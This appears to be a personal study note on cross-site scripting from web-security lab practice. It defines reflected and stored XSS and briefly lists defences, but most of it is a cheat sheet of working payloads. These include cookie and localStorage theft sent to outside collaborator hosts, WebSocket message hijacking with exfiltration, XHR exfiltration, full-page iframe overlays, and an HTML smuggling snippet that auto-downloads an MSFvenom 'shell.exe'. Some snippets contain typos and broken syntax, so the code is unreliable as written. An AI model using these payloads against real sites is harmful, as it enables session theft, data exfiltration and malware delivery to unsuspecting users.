---
tags:
  - security
  - web
aliases:
  - XSS
---
A [[Security Vulnerability|Vulnerability]] that allows injection of javascript from third parties on a webpage.
# Non-Persistent/Reflective XSS
Non-persistent because it exploits sessions
- Website allows scripts to be ran in user input
- Attacker emails a modified link to a user
### Example:
A site has a user input field that returns a paragraph tag with the input inside it. If a user inputs javascript. it can be arbitrarily ran.
![[Cross Site Scripting-20250208013518414.webp|499]]
### Example2:
```
https://site.com/search?q=
```
# Persistent/Stored XSS
- Attacker posts payload that is stored on the webserver
- Everybody who visits that website also gets the payload
![[Cross Site Scripting-20250208013845670.webp|720]]
# Solutions
- Disabling all javascript. May be unpleasant as most webpages require javascript to function
- Setup input validation
- Setup output encoding to only return certain symbols
# Uses
- Evasion techniques: https://www.owasp.org/index.php/XSS_Filter_Evasion_Cheat_Sheet
### Classic OnError
```js
<img src="x" onerror="alert('XSS')">
```

### Class Redirect
```html
<img src="x" onerror="document.location='https://9u4xluzppjvrge07moeaf8fykpqge72w.oastify.com/?'+document.cookie">
```
### Redirect
```js
<script>document.location="https://YOUR-LAB-ID.web-security-academy.net/my-account/wcd.js"</script>
```
### [[WebSocket Hijacking]]
```js
var ws = new WebSocket("wss://0acb003304fe301e8023033900f900cf.web-security-academy.net/chat");

ws.onopen = () => ws.send("READY");


ws.onmessage = function (evt) {
      console.log("EVNET");
      var message = evt.data;
      fetch("https://jzmrsokuzcz3gquw83xz8wqeg5mwanyc.oastify.com", {method: 'POST', mode: 'no-cors', body: evt.data});
};

```
### [[Cookies|Cookie]] Theft
```js
<script>var i=new Image;i.src="http://...oastify.com/?"+document.cookie;</script>
```
### [[Javascript Local Storage]]
```
<script>var i=new Image;i.src="http://...oastify.com/?"+localStorage.getItem("keyname");</script>
```
Can be uesd to trigger [[Cross Site Request Forgery|CSRF]]
### Redirect Link
```
<script>window.location="http://mysite.com"<script>
```
Can use [[HTTrack]] to clone a website
### Exfiltrating With Custom [[XML HTTP Request|XHR]]
```
<script>
	var xhr = new XMLHttpRequest();
	xhr.open("GET", "https://mysite.com", true);
	xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded")
	xhr.onreadystatechange = function () {
		if (this.readyState != 4) return;
		if (this.status == 200) {
			var data = this.responseText;
			var xhrCallback = new XMLHttpRequest();
			xhrCallback.open("POST", "http://...oastify.com", true)	;
			xhrCallback.send(data);
		}
	})
	xhr.send();
</script>
```
# [[Browser Exploitaiton Framework XSS]]
# [[Javascript Keylogger]]
# Full page [[IFrame]]
```
<iframe src="https://mysite.com" style="position:fixed; top:0; left;0; bottom:0; right:0; width:100%; height:100%; border:none; margin:0; padding:; overflow:hidden; z-index:99999;></iframe>
```
### Capturing Auto-Filled Password
Look for a password manager extension that auto pastes
### [[HTML Injection]] for Website Defacement
### [[HTML Smuggling]] Auto Download
1. Generate payload with [[MSFvenom]]
2. Encode with base64
3. Insert into payload
```
<script>
function base64ToArrayBuffer(base64) {
	var bin_str = window.atob(base64);
	var len = bin_str.length;
	var bytes = new Uint8Array(len);
	for (var i = 0; i < len; i++) {
		byes[i] = binary_String.charCodeAt(i);
	}
	return bytes.buffer;
}
var file = '/EiD5F129D.....'
var data = base64ToArrayBuffer(file);
var blob = new Blob([data], [type: 'octet/stream]);
var filename = 'shell.exe';
var a = doument.createElement('a');
document.body.appendChild(a);
a.style='display:none';
var url = window.URL.createObjectURL(blob);
a.href=url;
a.download=fileName;
a.click()
window.URL.revokeObjectURL(url);
</script>
```
# Concepts
- [[CSP Bypass by FormAction]]
- [[Dangling Markup]]
- [[Form Injection]]
- [[XSS Fake Login Box]]